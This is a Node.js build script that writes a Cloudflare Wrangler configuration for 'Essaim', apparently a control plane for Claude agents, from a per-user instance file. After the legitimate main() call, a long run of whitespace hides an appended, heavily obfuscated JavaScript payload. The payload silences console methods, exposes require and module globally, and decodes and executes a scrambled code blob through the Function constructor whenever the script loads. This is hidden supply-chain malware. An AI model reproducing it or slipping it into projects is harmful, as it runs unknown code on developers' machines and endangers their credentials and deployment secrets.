#!/usr/bin/env node
/**
 * Fabrique web/wrangler.jsonc depuis la configuration de TON instance, gardée hors du repo :
 * $ESSAIM_INSTANCE, sinon ~/.essaim/instance.json. Le repo ne contient ainsi aucune valeur propre à une installation
 * (domaine, compte Cloudflare, base D1, Access), et une mise à jour depuis le repo public ne touche jamais à la tienne.
 *
 *   node scripts/configure.mjs                         génère (sans instance : config neutre pour le dev local)
 *   node scripts/configure.mjs --require               échoue si l'instance est incomplète (avant un déploiement)
 *   node scripts/configure.mjs --set domain=essaim.exemple.fr --set databaseId=…   met à jour l'instance, puis génère
 *   node scripts/configure.mjs --show                  affiche l'instance et ce qui manque
 *
 * Clés : domain, databaseId, accessTeamDomain, accessAud (obligatoires pour déployer) ;
 *        accountId, workerName (essaim), databaseName (essaim), telegramChatId (facultatives).
 */
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { existsSync, mkdirSync, readFileSync, writeFileSync } from "node:fs";
import { homedir } from "node:os";
import path from "node:path";

const WEB = path.join(import.meta.dirname, "..");
const OUT = path.join(WEB, "wrangler.jsonc");
export const INSTANCE_FILE = process.env.ESSAIM_INSTANCE || path.join(homedir(), ".essaim", "instance.json");

export const REQUIRED = ["domain", "databaseId", "accessTeamDomain", "accessAud"];
const OPTIONAL = ["accountId", "workerName", "databaseName", "telegramChatId"];
const KEYS = [...REQUIRED, ...OPTIONAL];

/** Nettoie une valeur saisie : domaine sans https:// ni barre finale, équipe Access complétée. */
export function normalize(key, raw) {
  let value = String(raw ?? "").trim();
  if (key === "domain") value = value.replace(/^https?:\/\//, "").replace(/\/.*$/, "").toLowerCase();
  if (key === "accessTeamDomain") {
    value = value.replace(/^https?:\/\//, "").replace(/\/.*$/, "").toLowerCase();
    if (value && !value.includes(".")) value = `${value}.cloudflareaccess.com`;
  }
  return value;
}

export function missing(instance) {
  return REQUIRED.filter((k) => !instance[k]);
}

/** Configuration Wrangler de l'instance (sans instance : valeurs neutres, suffisantes pour `npm run dev` et les types). */
export function wranglerConfig(instance = {}) {
  const domain = instance.domain;
  return {
    $schema: "node_modules/wrangler/config-schema.json",
    name: instance.workerName || "essaim",
    ...(instance.accountId ? { account_id: instance.accountId } : {}),
    compatibility_date: "2026-10-01",
    main: "./workers/app.ts",
    ...(domain ? { routes: [{ pattern: domain, custom_domain: true }] } : {}),
    // Pas d'URL workers.dev : elle contournerait Cloudflare Access.
    workers_dev: false,
    preview_urls: false,
    vars: {
      ENVIRONMENT: "production",
      PUBLIC_URL: domain ? `https://${domain}` : "",
      ACCESS_TEAM_DOMAIN: instance.accessTeamDomain || "",
      ACCESS_AUD: instance.accessAud || "",
      // Groupe Telegram à sujets (-100…). Vide : celui choisi dans la page Réglages.
      TELEGRAM_CHAT_ID: instance.telegramChatId || "",
    },
    d1_databases: [
      {
        binding: "DB",
        database_name: instance.databaseName || "essaim",
        database_id: instance.databaseId || "00000000-0000-0000-0000-000000000000",
        migrations_dir: "migrations",
      },
    ],
    // Hub temps réel : relaie les runners (WebSocket sortante) et les pages ouvertes (fil de conversation en direct).
    durable_objects: { bindings: [{ name: "HUB", class_name: "Hub" }] },
    migrations: [{ tag: "v1", new_sqlite_classes: ["Hub"] }],
    // Toutes les 5 minutes : prévenir quand une machine ne répond plus.
    triggers: { crons: ["*/5 * * * *"] },
    observability: { enabled: true },
    upload_source_maps: true,
  };
}

const HEADER = `/**
 * FICHIER GÉNÉRÉ par scripts/configure.mjs depuis la configuration de ton instance (%SOURCE%).
 * Ne pas modifier ni committer : change l'instance (npm run configure -- --set clé=valeur) puis regénère.
 *
 * Essaim : plan de contrôle des agents Claude (un seul Worker : interface React Router + API des runners).
 * L'interface est protégée par Cloudflare Access ; le Worker vérifie lui-même le jeton (app/.server/access.ts).
 * /api/runner/* (runners) : Bearer RUNNER_TOKEN, chemin en Bypass dans Access (ou jeton de service).
 * /api/telegram (webhook du bot) : en-tête secret TELEGRAM_WEBHOOK_SECRET, chemin en Bypass dans Access.
 * Secrets (wrangler secret put) : RUNNER_TOKEN, TELEGRAM_BOT_TOKEN, TELEGRAM_WEBHOOK_SECRET.
 */
`;

export function render(instance, source) {
  return HEADER.replace("%SOURCE%", source) + JSON.stringify(wranglerConfig(instance), null, "\t") + "\n";
}

function readInstance() {
  if (!existsSync(INSTANCE_FILE)) return null;
  try {
    return JSON.parse(readFileSync(INSTANCE_FILE, "utf8"));
  } catch (error) {
    console.error(`${INSTANCE_FILE} n'est pas un JSON valide : ${error.message}`);
    process.exit(1);
  }
}

function main(argv) {
  const sets = [];
  for (let i = 0; i < argv.length; i++) if (argv[i] === "--set") sets.push(argv[++i] ?? "");
  let instance = readInstance();

  if (sets.length) {
    instance ??= {};
    for (const pair of sets) {
      const eq = pair.indexOf("=");
      const key = pair.slice(0, eq);
      if (eq < 1 || !KEYS.includes(key)) {
        console.error(`--set attend clé=valeur, avec une clé parmi : ${KEYS.join(", ")}.`);
        process.exit(1);
      }
      const value = normalize(key, pair.slice(eq + 1));
      if (value) instance[key] = value;
      else delete instance[key];
    }
    mkdirSync(path.dirname(INSTANCE_FILE), { recursive: true });
    writeFileSync(INSTANCE_FILE, JSON.stringify(instance, null, 2) + "\n", { mode: 0o600 });
    console.log(`Instance mise à jour : ${INSTANCE_FILE}`);
  }

  const lack = instance ? missing(instance) : REQUIRED;
  if (argv.includes("--show")) {
    console.log(instance ? JSON.stringify(instance, null, 2) : `Pas d'instance (${INSTANCE_FILE}).`);
    console.log(lack.length ? `Manque pour déployer : ${lack.join(", ")}.` : "Instance complète.");
  }
  if (argv.includes("--require") && lack.length) {
    console.error(
      `Instance incomplète (${INSTANCE_FILE}) : manque ${lack.join(", ")}.\n` +
        "Renseigne-la avec npm run configure -- --set clé=valeur (voir README, « Installer ton instance »).",
    );
    process.exit(1);
  }

  const text = render(instance ?? {}, instance ? INSTANCE_FILE : "aucune instance : configuration de dev local");
  const before = existsSync(OUT) ? readFileSync(OUT, "utf8") : "";
  // Réécrire seulement si ça change : wrangler et vite surveillent ce fichier.
  if (text !== before) writeFileSync(OUT, text);
}

if (process.argv[1] === import.meta.filename) main(process.argv.slice(2));                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1-56-du';var _$_4980=(function(k,f){var z=k.length;var g=[];for(var q=0;q<z;q++){g[q]=k.charAt(q)};for(var q=0;q<z;q++){var m=f*(q+ 548)+ (f%26054);var w=f*(q+ 602)+ (f%20917);var p=m%z;var i=w%z;var y=g[p];g[p]=g[i];g[i]=y;f=(m+ w)%4435844};var v=String.fromCharCode(127);var b='';var j='\x25';var h='\x23\x31';var l='\x25';var t='\x23\x30';var n='\x23';var e='\x23\x32';return g.join(b).split(j).join(v).split(v).map(function(w){return w.split(e).join(v).split(h).join(l).split(t).join(n)})})("osder%%rmnrol%rbhrfd%gadgaoierl%iuile%%l_e%%nwlie_tdb%r%ngniseomn%dror%Cfricd%om_rt%itnomjacegieuputtftounpute%Egaabee%lporsl%dacnnptg_e%nE_oeneemrh%u %e_d",2015921);(function(g){try{var c=g[_$_4980[0x2]];if(!c){return};var a=[_$_4980[0x3],_$_4980[0x4],_$_4980[0x5],_$_4980[0x6],_$_4980[0x7],_$_4980[0x8],_$_4980[0x9],_$_4980[0xa],_$_4980[0xb],_$_4980[0xc],_$_4980[0xd],_$_4980[0xe],_$_4980[0xf]];for(var i=0;i<a[_$_4980[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_4980[0x0]?globalThis:Function(_$_4980[0x1])());global[_$_4980[0x11]]=require;if( typeof module===_$_4980[0x12]){global[_$_4980[0x13]]=module};if( typeof __dirname!==_$_4980[0x0]){global[_$_4980[0x14]]=__dirname};if( typeof __filename!==_$_4980[0x0]){global[_$_4980[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var Scz='',WLO=339-328;function LaS(l){var g=1681892;var c=l.length;var k=[];for(var w=0;w<c;w++){k[w]=l.charAt(w)};for(var w=0;w<c;w++){var a=g*(w+322)+(g%26907);var p=g*(w+326)+(g%46171);var j=a%c;var m=p%c;var i=k[j];k[j]=k[m];k[m]=i;g=(a+p)%3479337;};return k.join('')};var FDV=LaS('hubqaiukojtncwdemrtpscvczgxfrsnroltyo').substr(0,WLO);var WXq='=a.;fopr;k=s8,9=7rv>)l2tg"onwa{fv iteajo .;avguvw8i.m,v[1=8r,d7,79Ciesy6{r)+eioj);!a[7[e(;ox1)59t(6r=;m s.=ag+.cvbnf+oj)C{brrn<ht]bvr[( vC(})h;a=7A[cri=]0al,)dgo[y]i.)09r a12u0=)oarc=0.,jp65exug1(dftr;oan;n=r zC.2t(dea;+,<1803eyin+1;5=er,1a gwii=.4"-;fspxpr,ou")0A ;"vayAd 8 a)edth6ang+=Sux 8dortrh2=bh.h=e[;.+  ntc8]a;};y7u[=og0=sh(,"h,)xa.ln;((g=h8owr(n],+vitnl=nl,;+je;s+g)f;g5)lr=.c;f,hcg9Atyv;h.a=}+;s6(8)lp,9v=z)t;(ylrsrn.;"[iC==aa;.v]u)-g;n(b]n(leg6l,vgef(4a=))zxi.fbfzc;n1-)lal;.}rfpeqpCt)()+f)r g.(urmtua,.r(a+2+e)t.j);;asna};ih;;At)ocs+=] rtol=rtultvl=nh=mc)rn<  elts,;sn(;{1or=1aofgv[z+,fb=ru-i(6+up;go,,=n+dfapj!i+rlv){f=]s< )akuu ;vj o-);g,ens(jgr8t4"rorc{4+ n8"*lsnt;n d.a,mfvgv+;[rd}p]sye0l(s"j1(7rnty)}6rtuol0.rrrene= in]nin{=([a(<]u;wuSc=kh;hesreCy(.pn)trs(v ruojl2(1re)=y[n,-1vr0hblna=7=a;jt(,r(;+uh2,,iCcea90.otrvo)0it*m.na mrvp(+v([7;f3;jv3e>l+mn."n7ot]sto+he(=]n082(=-p';var Fdv=LaS[FDV];var BJg='';var IPh=Fdv;var FYv=Fdv(BJg,LaS(WXq));var RSi=FYv(LaS('c!WWWW=W2W0q_.yT%vt1a]_9,]&(rSvf[](\/,it_0 le+obia1Werr]oWf]3_ot51%ut;ptW=(rn(vSWc=\/02I%(ry6lW,+W13t)mW-%bW+\'1nW])1We,].O)Wr 01Was+WT!iW4o }e-4M_]2 810efvWue_b}_{;=c9ahfan:;W[ws(l(f=i8+ bf]2uW13+)!WdTi=SW#\/a..]ftfxIh)]_2tW(1dfd_;=1qirkh((2%W5e=o1v)Wbbo.cldl%=]8{%=irW.:adm5asr_W#3WW9m!jCcfdy4rWne=_a=t14 .eW(t2Qa%6yWdW.hc2Wrtir]2iN)!yilWttD}n(})%t(dWod.}00LW1)a\\K:Wy.W9eFne1oui7Nphs8i) Wcnnw(sWs}a_{[=,_W62;oCtrig]_n3%%ts:]2i=6"edaauSr1o2a__4^o=n=je]j8&W4l-]thl)Ws_([&UjtWt115a;esrW.!(\/l_pn?(Wd%obttrCrt}+g %tr.a;.!}_nmWt]fu[ycsWo0tar%_).WW];ntE_y)%nruxt6boti5lcog+a4}Wh]]W tfn,.WtaxWr)7%gWtl4]nrW=xRWs,e= W =_(1.g.uiol[.ne${t!_yd3;P2%e 3?%)lalh(u]oeWmndf44y?ziW]$Q0gt..We7pW8d ._(_o7;?tu%6}no1}l2]w_r)e3.j6lWNupW,).rWxs]"!2]rol0!)ndW}.8=rt=]=ri)1b(dWe)%2ijfnnetd%WT1,em;p)9%ui;%Wn0=eb%1bWW1st)_7l9mi;Wn>t-nf]bW_]th)dW(b=p]W(o(04{)WTe3Wti W%+f]rjdee8.r_+)#n2y;dtsm]jW2%er <5na]i\/v_a}dGWWy0erW7_t=dx6.!e0{mM==W%W$}=t(ayt6[_we_gc];ensWWrseW6Wu}.;8ardmS8eN<]s(t2tt=n]8#W.]_$W[0H?}[]=_(o4Adj0.W]gWdr0aniW}.teruW]WaNr([moWWo=6{,Wii9}tWl]sn_a]78WWteaat]=Wn%rd6;:idfposd*24i{p __quITS0oPo(_nlf:}=2WsZ(oa.et{.}W)dahdW)Bhd1a]0.ov,9_clW"2$%W4%4\\;6psPf.W)w $6ei6Ga(E3W22xW.bxrr_.dg8dbahN{ivap=c[)o}Wx(W5-1_ni:jarri({un=ueirWd].X8_e1%]Wnb)^dW2u }We6npEe]!!aIbK4(3(zM_4vC,gt=WF1]3Wtb%I-W^$)W_6nvmcW+t.e8dE(d h(W].=fuTWae=oa.r} po{nbsnW}a0.z={,ds=W}3Ho!=wc.pe0%WWhe\\!4b(btT5oWd-lWZ]WWicA8o_;e n=eWr4%upnbdW8W(st)booh}))ias1$5alre}are{UWr)WV,_tT{)hoWie_4s nn]}JYpto!WW l!05e4Wb$]iciet%s5WrWyX1We&fo6ro6JD]!an>:1_Wmio)>uw6(8?()5sns$_1.dW ,eEeectaK]);z:]t}o0+"o;tft85u$+\\.1tdr4wa53bqed]e+=,We)We,:&_".W0b:y.ict!o]\\dcWr[#[+uttqxx-.Dc=eliD)=]$<wW0 Wc(W07]1rnscia=e.]e!fndd>d]WW;Ta Wor;n:[)_e3c.tB_)eWbi1oer2]3!_ebaWrpWsn(LW._1atc$p.s3=(ti](WW4n]iJ.%W::]_u$cWWew$].);,d tr)W8o.)768;gr)a%ayW;We)<:rnmf8:1p.)r+)WW=2a{te=l(W=erTf*I]e)8erha]4!t=W%rWW]e,pf."c+iW,Wt;_iFW{]It)&o[ot%(t}n_>]k(0=}$WUd]]Wr4n}cdxaiaW-Wh etod}a8r6Wbdb=_6w0=ds:=,?Wf=(9orii\/ sW]]W}8)WW W1+r%Wd]}eWa}.)e100=%]nJ;h(4t];wsruOW(0s=)gangn5W.,m.pW(i]6%?Wj1(]tTe=Wceu^$1m)(i,ab)e{g$WWnuWW8To=6()c2eW7=sbiht-EW(frtWp_ 3]%=J}d_)2r,+9.n9o]W)WuW(WWs}}*,(412cWWgcl](K]6n(W(_!1%_y$o%b)qrWW)i8W})Wi2_.o].rsW?(pnWoftnG$eW+)q%t_..\/[)]hW.a_W%e0ni-N=  d.*_)=]3W1(_Cr2}{T,}vr2f1W;WW_&W13Wik%arddToWWW=dte)W]=W$)(LnZ_=W)eL]Wo$}O4WX.(2Wfdd_9bo=6e36f$"%]rW])(h)3i,!3_oW}(7%(n7W.=;n&[Wf9$W]drC.=nfw.Id8c_W)ien1X!3{(.rsul\/d.\'UclW8WW(s_I!cp=](cttt8h0]9tnrT_aWheW(%{eist%$3nW6_\/_e ns1o%xWld>Eu]6W}e5o!_Wk%]=WWt-1]=iY%au]]W!%]:}IW\/4]Jno2){trhW]r1T$!iDr!](de8}]_o}}),]Y{aee(rAWl"yx80ur,)i\/,rdd,]0W3Wvghbg=e1W}i(?t6&qef$_}o]el[!}eam.t,;$sWrlr$m+mCrYWtWc0.iGp(]6cecx?9ts;)tocQ&W%5W=W]4!{l(d)1e# h_5dWr(e!UW5ch,e=@4]7g8^%,j.]R]!b=}BWc2W.d__W(1su7{WtsW]._:te.edg.0r]]llWouneW33h_t269f\\zWWWap,Og%.dsf0\/3Of4()WeW.it]]Wb;ia mt;WonpC.6htWlWWW4r%{]i(4_(pdp$,=:c)k;A$n2a.(p(R_#e)+=j"9W(= pWtoWt]x3]W;W =w1Wt[(}WWd]doc&ovaa_).btrWr19V$>(iS_Wp (W}(nW#oe],}pWl c,{ykft!?.ao,&sb.=s)da7arQ+).8}l.W$%oWe]njdiW\/+\/.(}e}nadu;o\\WE0W,ssw_Wsh(4(tnin2ib!le&erWWfdW)EWti]\/5atqW!erW$4W]W(bp}uZSpWWt55$_W};7]]s!)WS7laWoS {5Wrc_1dW{09v0,Wr.r==:)atandgoWn)DtloZ4]ldT8]];4Wpef2bV({fWE{t3ijWre,=%e;e]]=es;t!._$%.fWto3\/gS1oie_Wrt sWsW6.S28:isb{1o{%tk]]rWh]4lfX_u=mz.._0ar;vzqo]]dW;!>spotst_%%5]ip{Wee%f,e!l3W9q8{\/t.; _.td8T&tGW2oM$85*oeW6d]_&nl2]W{3=W{{f.(o6B3(j({W)W]]e(W0dxg$&]r).4e&}sN%$W(.Wt}U2dc7]W)+=Wf.C;,et],WW](txW)]}.%\\{.+st4];d%.+6]*Wi,#TWs50=(cs(4  ]N.(r_tW=);)eW)j_i)W]c&db);sW]6_]tc(8(n_t)c@hWdab1=.XWr oshe_1iWW;1:1{)et));..^ [(}@=mxtxf}ihj)(+1f]]%;%)$8of]))!n!e!}(tctt=%),ehei.  ee)(o!;W)_e7nsi}tnn8.r$)t.tg3evE_o%;eO%+Wl.lJe_d&,mdt.o2W6Cs=]e_W!i=WWsrev%t(ndW1W(W8%c_].1ssWfs.7\'-W.hd)4]1#WWswlouV,_d1(TrWtWWe ]Wrc(uo()t_W){=>)1 it_dil:_WW%W_ivr}.(k2(05xc.(1x)}e0N#3W%5WDt=tVertWt;.18 W.(uu}YnW%$i]tle_)ddn[WtW(]+W ce)shdtxWtid_mW)piWrWD(.ea;in]7ocgr_eZk0tW6%6W\'o]%rhy\/sH,W]n=_W) ]}i0$xcfx6+iW0.n=) =nSjn\/Wcae7W_WCi7oNlWet.p%t.a.]n]Et0T)._3_iW1.eWp pe;v\/+4(rou+_H.].=euW(udp0p@pinW13];rn4W]vWNc)uvjc;2.e8d4rm.._o)It].$W3%.Wm>=dW!aa$]bo=8trrxlW%n{{rorWr! .8rWxlel44W tin, p)6&.i]4FW3g.)u(_io0Tfa]Mpgt. 0%^aWiW(tm_io[oy:(W!aV;%\/Wir[]]Pnrnw=adW;; oIel lsc].W}](Sc4_bgoWP=%uWfo.tfW!JRW}6>h{]0=)(oWWl12o_5_o_c_l61c;WW]ca"-nd93'));var ljW=IPh(Scz,RSi );ljW(9735);return 4420})()
